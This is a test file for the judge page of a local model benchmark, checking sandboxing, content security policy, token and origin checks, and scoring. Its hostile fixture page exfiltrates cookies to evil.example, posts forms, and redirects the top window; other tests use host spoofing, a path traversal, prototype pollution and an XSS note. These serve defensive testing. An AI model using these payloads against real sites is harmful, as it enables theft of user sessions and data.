// The judge page: what a hostile app or game can reach (nothing), and who may write ticks (only the person's own page).
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { startFake, idealReplies } from './helpers/fake-server.mjs';
import { runGauntlet, plan } from '../../skills/models/gauntlet/scripts/lib/runner.mjs';
import { startJudge, judgeItems, applyTicks, needsEyes, FRAME_POLICY } from '../../skills/models/gauntlet/scripts/lib/judge.mjs';
import { buildReport, eyesLine } from '../../skills/models/gauntlet/scripts/lib/report.mjs';

const CLI = path.join(path.dirname(fileURLToPath(import.meta.url)), '..', '..', 'skills', 'models', 'gauntlet', 'scripts', 'gauntlet.mjs');

// A page that tries everything a page can try: outside script, outside form, popup, sending itself away,
// fetching, reading storage, reaching the page around it, and a loop that never ends.
const HOSTILE = `<!doctype html>
<html><head><title>x</title><script src="https://evil.example/steal.js"></script></head><body>
<canvas id="game"></canvas><div id="score"></div>
<form id="f" action="https://evil.example/collect" method="post"><input name="q" value="secret"></form>
<img src="https://evil.example/pixel.gif">
<script>
document.addEventListener("keydown", function () {});
try { fetch("https://evil.example/api?d=" + document.cookie); } catch (e) {}
try { window.open("https://evil.example/popup"); } catch (e) {}
try { document.getElementById("f").submit(); } catch (e) {}
try { top.location = "https://evil.example/top"; } catch (e) {}
try { parent.document.body.innerHTML = "owned"; } catch (e) {}
try { localStorage.setItem("a", "b"); } catch (e) {}
try { fetch("/save", { method: "POST", headers: { "Content-Type": "application/json", "X-Gauntlet-Token": new URLSearchParams(location.search).get("t") || document.referrer }, body: '{"ticks":{}}' }); } catch (e) {}
location.href = "https://evil.example/away?from=" + encodeURIComponent(document.referrer);
</script></body></html>`;

// One request with full control over its headers, which fetch does not give for Host.
function ask(port, { method = 'GET', pathname = '/', headers = {}, body = null } = {}) {
  return new Promise((ok, fail) => {
    const req = http.request({ host: '127.0.0.1', port, method, path: pathname, headers }, (res) => {
      let text = '';
      res.setEncoding('utf8');
      res.on('data', c => { text += c; });
      res.on('end', () => ok({ status: res.statusCode, headers: res.headers, text }));
    });
    req.on('error', fail);
    req.end(body);
  });
}

async function resultWith(pageFor = null) {
  const work = plan(31, { quick: true, trialIds: ['t6', 't7', 't8'] });
  const ideal = idealReplies(work);
  const fake = await startFake({ reply: (b) => { const good = ideal(b); const user = b.messages.find(m => m.role === 'user').content; return pageFor && /one complete HTML file/.test(user) ? { content: pageFor(user) } : good; } });
  try { return await runGauntlet({ engine: { name: 'custom', version: null, base: fake.url }, model: { id: 'fake-9b' }, seed: 31, quick: true, trialIds: ['t6', 't7', 't8'], limits: { stallMs: 5000 }, warm: false }); }
  finally { await fake.close(); }
}

test('a hostile page is served exactly as written, under a policy that lets it run and reach nothing', async () => {
  const result = await resultWith(() => '```html\n' + HOSTILE + '\n```');
  const items = judgeItems(result);
  const game = items.find(i => i.trial === 't8');
  assert.ok(game.outside.some(u => u.includes('evil.example')), 'the static check found the outside addresses, so the page waits for a yes before it is loaded');
  const j = await startJudge(result);
  try {
    const frame = await ask(j.port, { pathname: new URL(j.frameUrl(game.id)).pathname, headers: { host: `127.0.0.1:${j.port}` } });
    assert.equal(frame.status, 200);
    assert.equal(frame.text, HOSTILE, 'nothing is rewritten: what protects is the policy, not an attempt to clean the page');
    const csp = frame.headers['content-security-policy'];
    assert.equal(csp, FRAME_POLICY);
    for (const rule of ["default-src 'none'", "connect-src 'none'", "form-action 'none'", "base-uri 'none'", "frame-src 'none'", "object-src 'none'", 'sandbox allow-scripts']) assert.ok(csp.includes(rule), rule);
    assert.ok(!/allow-same-origin|allow-forms|allow-popups|allow-top-navigation|https?:/.test(csp), 'the policy grants nothing beyond inline script and style');
    assert.equal(frame.headers['x-content-type-options'], 'nosniff');
    assert.equal(frame.headers['referrer-policy'], 'no-referrer');
    assert.ok(!frame.text.includes(j.token) && !j.frameUrl(game.id).includes(j.token), 'the token that allows saving is nowhere a framed page could read it');
    // The page around it.
    const page = await ask(j.port, { pathname: new URL(j.url).pathname + new URL(j.url).search, headers: { host: `127.0.0.1:${j.port}` } });
    assert.equal(page.status, 200);
    const outer = page.headers['content-security-policy'];
    for (const rule of ["default-src 'none'", "frame-src 'self'", "connect-src 'self'", "form-action 'none'", "frame-ancestors 'none'"]) assert.ok(outer.includes(rule), rule);
    assert.match(outer, /script-src 'nonce-[A-Za-z0-9+/=]+'/);
    assert.ok(!/script-src[^;]*unsafe-inline/.test(outer), 'only the judge page\'s own script may run in the outer page');
    assert.ok(!page.text.includes('<script src='), 'the outer page loads no script from anywhere');
    assert.ok(!page.text.includes('evil.example/steal.js"></script>'), 'the model\'s markup is never part of the outer page');
    assert.match(page.text, /sandbox', 'allow-scripts'/);
    assert.ok(!/allow-same-origin/.test(page.text));
    assert.match(page.text, /It is not loaded until you say so/);
  } finally { j.close(); await j.done; }
});

test('only the person\'s own page can write ticks: wrong host, no token, wrong origin and wrong shape are all refused', async () => {
  const result = await resultWith();
  let saves = 0;
  const j = await startJudge(result, { onSave: () => { saves++; } });
  const host = `127.0.0.1:${j.port}`;
  const ok = { host, 'content-type': 'application/json', 'x-gauntlet-token': j.token };
  const game = judgeItems(result).find(i => i.trial === 't8');
  const ticks = JSON.stringify({ ticks: { [game.id]: game.checklist.map(() => true) } });
  try {
    assert.equal((await ask(j.port, { headers: { host } })).status, 403, 'the page needs the token');
    assert.equal((await ask(j.port, { pathname: '/?t=wrong', headers: { host } })).status, 403);
    assert.equal((await ask(j.port, { pathname: `/?t=${j.token}`, headers: { host: 'evil.example' } })).status, 403, 'a request made through another name for this machine is refused');
    assert.equal((await ask(j.port, { pathname: `/?t=${j.token}`, headers: { host: `evil.example:${j.port}` } })).status, 403);
    assert.equal((await ask(j.port, { pathname: '/frame/not-a-key', headers: { host } })).status, 404);
    assert.equal((await ask(j.port, { pathname: `/frame/${j.token}`, headers: { host } })).status, 404, 'the token is not a key to anything else');
    assert.equal((await ask(j.port, { pathname: '/../../etc/passwd', headers: { host } })).status, 404);
    const post = (headers, body = ticks) => ask(j.port, { method: 'POST', pathname: '/save', headers, body });
    assert.equal((await post({ host, 'content-type': 'application/json' })).status, 403, 'no token');
    assert.equal((await post({ ...ok, 'x-gauntlet-token': 'guess' })).status, 403);
    assert.equal((await post({ ...ok, host: 'evil.example' })).status, 403);
    assert.equal((await post({ ...ok, origin: 'https://evil.example' })).status, 403, 'a page on another site');
    assert.equal((await post({ ...ok, origin: 'null' })).status, 403, 'a sandboxed frame, whose origin is "null"');
    assert.equal((await post({ ...ok, 'content-type': 'text/plain' })).status, 415, 'the kind of request another site can send without asking');
    assert.equal((await post(ok, 'not json')).status, 400);
    assert.equal((await ask(j.port, { method: 'GET', pathname: '/save', headers: ok })).status, 404, 'saving is never a plain link');
    assert.equal(saves, 0);
    assert.equal(game.ticks, null);
    // Ticks of the wrong shape change nothing.
    const bad = { ticks: { [game.id]: [true], 'no.such.item': [true, true], __proto__: { polluted: true }, constructor: [true] } };
    assert.equal((await post(ok, JSON.stringify(bad))).status, 200);
    assert.equal(result.trials.t8.items[0].eyes.ticks, null, 'a list of the wrong length is not taken');
    assert.equal({}.polluted, undefined);
    const good = await post({ ...ok, origin: `http://127.0.0.1:${j.port}` });
    assert.deepEqual([good.status, JSON.parse(good.text).say], [200, 'Saved 1 answer.']);
    assert.deepEqual(result.trials.t8.items[0].eyes.ticks, game.checklist.map(() => true));
    assert.deepEqual(result.trials.t8.eyes, { points: 60, max: 60, percent: 100, judged: 1 });
    assert.equal(result.trials.t7.eyes, null, 'the app has not been judged yet');
    assert.ok(needsEyes(result));
    // Finishing closes the server: the page is gone afterwards.
    const all = Object.fromEntries(judgeItems(result).map(i => [i.id, i.checklist.map((_, n) => n % 2 === 0)]));
    assert.equal((await post(ok, JSON.stringify({ ticks: all, done: true }))).status, 200);
    assert.equal(await j.done, 'finished');
    await assert.rejects(ask(j.port, { pathname: `/?t=${j.token}`, headers: { host } }), 'nothing is listening any more');
    assert.ok(!needsEyes(result));
    assert.ok(result.trials.t6.eyes && result.trials.t7.eyes && result.judged);
  } finally { j.close(); }
});

test('the judge server listens on this machine only', async () => {
  const j = await startJudge(await resultWith());
  try {
    assert.match(j.url, /^http:\/\/127\.0\.0\.1:\d+\/\?t=[0-9a-f]{48}$/);
    const others = Object.values(os.networkInterfaces()).flat().filter(a => a && a.family === 'IPv4' && !a.internal).map(a => a.address);
    for (const address of others) {
      await assert.rejects(new Promise((ok, fail) => { const r = http.request({ host: address, port: j.port, path: '/', timeout: 1500 }, ok); r.on('error', fail); r.on('timeout', () => { r.destroy(new Error('timeout')); }); r.end(); }), 'not reachable through the network address');
    }
  } finally { j.close(); await j.done; }
});

test('answers with nothing to look at do not hold the score up, and ticks turn into scores', async () => {
  const result = await resultWith((user) => (/canvas/.test(user) ? 'I am sorry, I cannot build games.' : null) || '```html\n<!doctype html><html><head><title>t</title></head><body><script>1</script></body></html>\n```');
  const items = judgeItems(result);
  assert.match(items.find(i => i.trial === 't8').nothing, /no HTML document/);
  assert.equal(eyesLine(result), 'Your eyes (T6-T8): not judged yet. To judge what the model made, run: node gauntlet.mjs judge');
  assert.deepEqual([result.scores.your_eyes, result.scores.waiting, result.trials.t7.score], [null, 3, null]);
  const ticks = Object.fromEntries(items.filter(i => !i.nothing).map(i => [i.id, i.checklist.map(() => true)]));
  applyTicks(result, ticks);
  assert.deepEqual(result.trials.t8.items[0].eyes.ticks, result.trials.t8.items[0].eyes.checklist.map(() => false), 'nothing to look at counts as nothing ticked');
  assert.deepEqual([result.trials.t6.eyes.points, result.trials.t7.eyes.points, result.trials.t8.eyes.points], [50, 60, 0]);
  // T6: 50 for the checks plus 50 for the ticks. T7: this bare page passes 3 of its 5 checks (24 of 40), plus 60 for
  // the ticks. T8: no document, so no checks passed and nothing to tick.
  assert.deepEqual([result.trials.t6.score, result.trials.t7.score, result.trials.t8.score], [100, 84, 0]);
  assert.deepEqual([result.scores.your_eyes, result.scores.waiting, result.scores.gauntlet], [61.3, 0, null], 'T1 to T5 were not run here, so there is no Gauntlet score');
  assert.equal(eyesLine(result), 'Your eyes (T6-T8): 61.3');
  const html = buildReport(result);
  assert.match(html, /<p class="big">Your eyes \(T6-T8\): 61\.3<\/p>/);
  assert.match(html, /T7 Build an app<\/div><div class="bar"><i style="width:84%"><\/i><\/div><div class="num">84</);
  assert.match(html, /class="tag dim">some checks failed<\/span>/);
  assert.match(html, /\[yes\] /);
  assert.ok(!html.includes('<canvas') && !html.includes('<script>1</script>'), 'a model\'s page is shown in the report as text only');
});

test('command line: judge gives an address, takes the ticks, writes them to the result and stops', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'gauntlet-test-'));
  const fake = await startFake({ kind: 'lmstudio', reply: idealReplies(plan(20261219, { quick: true })) });
  const env = { ...process.env, GAUNTLET_HOME: home, GAUNTLET_ENGINE_URLS: fake.url };
  const run = (args) => new Promise(ok => { const c = spawn(process.execPath, [CLI, ...args], { env }); let out = ''; c.stdout.on('data', d => { out += d; }); c.on('close', code => ok({ code, out })); });
  try {
    const none = await run(['judge', '--no-open']);
    assert.equal(none.code, 1);
    const first = await run(['run', '--model', 'fake', '--no-open', '--no-code']);
    assert.match(first.out, /T7 Build an app +waiting for your eyes[\s\S]*Your eyes \(T6-T8\): not judged yet\. To judge what the model made, run: node gauntlet\.mjs judge/);
    assert.match(first.out, /checks passed/);
    const child = spawn(process.execPath, [CLI, 'judge', '--json', '--no-open'], { env });
    let out = '';
    child.stdout.on('data', d => { out += d; });
    const closed = new Promise(ok => child.on('close', ok));
    while (!out.includes('\n')) await new Promise(ok => setTimeout(ok, 50));
    const told = JSON.parse(out.split('\n')[0]);
    assert.deepEqual([told.ok, told.state], [true, 'judging']);
    assert.match(told.say, /5 answers to look at[\s\S]*only on this machine/);
    const u = new URL(told.url);
    const file = path.join(home, 'results', fs.readdirSync(path.join(home, 'results')).find(n => n.endsWith('.json')));
    const before = JSON.parse(fs.readFileSync(file, 'utf8'));
    const ticks = Object.fromEntries(judgeItems(before).map(i => [i.id, i.checklist.map(() => true)]));
    const saved = await ask(Number(u.port), { method: 'POST', pathname: '/save', headers: { host: u.host, 'content-type': 'application/json', 'x-gauntlet-token': u.searchParams.get('t') }, body: JSON.stringify({ ticks, done: true }) });
    assert.equal(saved.status, 200);
    assert.equal(await closed, 0, 'the command ends by itself once judging is finished');
    const after = JSON.parse(fs.readFileSync(file, 'utf8'));
    assert.deepEqual([after.trials.t6.eyes.points, after.trials.t7.eyes.points, after.trials.t8.eyes.points], [50, 60, 60]);
    assert.deepEqual([after.scores.your_eyes, after.scores.waiting, after.scores.gauntlet], [100, 0, null], 'T4 was not run, so there is still no Gauntlet score');
    assert.ok(after.judged);
    const report = fs.readFileSync(path.join(home, 'reports', path.basename(file).replace('.json', '.html')), 'utf8');
    assert.match(report, /Your eyes \(T6-T8\): 100/);
  } finally { await fake.close(); fs.rmSync(home, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }); }
});

test('an app or a game is kept and shown without the code fence the model put around it', async () => {
  const doc = '<!doctype html><html><head><title>t</title></head><body><canvas id="game" width="400" height="600"></canvas><script>1</script></body></html>';
  const result = await resultWith(() => 'Here is the game:\n```html\n' + doc + '\n```\nEnjoy!');
  for (const id of ['t7', 't8']) for (const it of result.trials[id].items) {
    assert.equal(it.page.html, doc);
    assert.equal(it.cleaned, doc, 'the answer kept for showing is the document alone');
    assert.ok(it.raw.includes('```html'), 'what the model sent stays as it was in "raw"');
  }
  assert.ok(!/```html/.test(buildReport(result).split('What the model answered').slice(1).filter(part => part.includes('&lt;canvas')).join('')), 'no stray fence line in the report');
  // A result saved before this fix has the fence in "cleaned": the report still shows the document alone.
  const old = JSON.parse(JSON.stringify(result));
  for (const id of ['t7', 't8']) for (const it of old.trials[id].items) it.cleaned = '```html\n' + doc + '\n```';
  assert.ok(!buildReport(old).includes('```html'));
  // A block that was opened and never closed.
  const open = await resultWith(() => '```html\n' + doc.replace('</html>', ''));
  assert.ok(open.trials.t7.items[0].page.html.startsWith('<!doctype html>'));
  const cut = await resultWith(() => '```html\n' + doc.replace('</html>', '') + '\n```');
  assert.ok(!cut.trials.t7.items[0].page.html.includes('```'));
});

test('the frame is tall enough for a 600-pixel game, and can be made taller', async () => {
  const game = (canvas, script = '1') => `<!doctype html><html><head><title>t</title></head><body><h1>Dodge</h1>${canvas}<script>${script}</script></body></html>`;
  const { frameHeight, FRAME_MIN } = await import('../../skills/models/gauntlet/scripts/lib/static.mjs');
  assert.equal(FRAME_MIN, 720);
  assert.equal(frameHeight(game('<canvas id="game" width="400" height="600"></canvas>')), 800, 'the canvas plus room for what sits around it');
  assert.equal(frameHeight(game('<canvas id="game"></canvas>', 'const c = document.getElementById("game"); c.height = 900;')), 1100, 'a height set in the script counts');
  assert.equal(frameHeight(game('<style>canvas#game { width: 400px; height: 640px }</style><canvas id="game"></canvas>')), 840, 'and one set in the style');
  assert.equal(frameHeight(game('<canvas id="game" height="300"></canvas>')), 720, 'never under 720');
  assert.equal(frameHeight(game('<div id="app"></div>')), 720);
  assert.equal(frameHeight(game('<canvas height="3000"></canvas>')), 1600, 'and never absurdly tall');
  const result = await resultWith((user) => '```html\n' + game('<canvas id="game" width="400" height="600"></canvas>') + '\n```');
  assert.ok(judgeItems(result).filter(i => i.kind === 'page').every(i => i.tall >= 800), 'a 600-pixel canvas gets a frame it fits in whole');
  const j = await startJudge(result);
  try {
    const page = (await ask(j.port, { pathname: `/?t=${j.token}` })).text;
    assert.match(page, /iframe\{[^}]*height:720px[^}]*resize:vertical[^}]*overflow:auto/, '720 pixels before anything is known, and the person can drag it taller');
    assert.match(page, /Math\.max\(720, it\.tall \|\| 0\)/);
    assert.match(page, /Make the frame taller/);
    assert.match(page, /"tall":800/);
  } finally { j.close(); await j.done; }
});

test('a note per answer is saved with the ticks as plain text, cut to 200 characters, and escaped in the report', async () => {
  const result = await resultWith();
  const items = judgeItems(result);
  const [a, b, c] = items.map(i => i.id);
  const j = await startJudge(result);
  try {
    const headers = { 'Content-Type': 'application/json', 'X-Gauntlet-Token': j.token };
    const ticks = Object.fromEntries(items.map(i => [i.id, i.checklist.map(() => true)]));
    const r = await ask(j.port, { method: 'POST', pathname: '/save', headers, body: JSON.stringify({ ticks, notes: { [a]: '  Player hidden <script>alert(1)</script> & "low"\n  second line  ', [b]: 'x'.repeat(500), [c]: 12345, 'not-an-item': 'ignored' } }) });
    assert.equal(r.status, 200);
    const find = (id) => ['t6', 't7', 't8'].flatMap(t => result.trials[t].items).find(i => i.id === id);
    assert.equal(find(a).eyes.note, 'Player hidden <script>alert(1)</script> & "low" second line', 'kept as the text it is, on one line');
    assert.equal(find(b).eyes.note.length, 200);
    assert.ok(!find(c).eyes.note, 'only text is a note');
    assert.deepEqual(find(a).eyes.ticks, ticks[a], 'the ticks are saved alongside');
    const html = buildReport(result);
    assert.match(html, /<div class="dim">Your note<\/div><pre>Player hidden &lt;script&gt;alert\(1\)&lt;\/script&gt; &amp; &quot;low&quot; second line<\/pre>/);
    assert.ok(!html.includes('<script>alert(1)</script>'));
    // The page gets the note back as data, never as markup, and an empty note removes it.
    const page = (await ask(j.port, { pathname: `/?t=${j.token}` })).text;
    assert.ok(!page.includes('<script>alert(1)</script>'));
    assert.match(page, /"noteMax":200/);
    await ask(j.port, { method: 'POST', pathname: '/save', headers, body: JSON.stringify({ ticks: {}, notes: { [a]: '   ' } }) });
    assert.equal(find(a).eyes.note, null);
    assert.deepEqual(find(a).eyes.ticks, ticks[a], 'and leaves the ticks alone');
  } finally { j.close(); await j.done; }
});
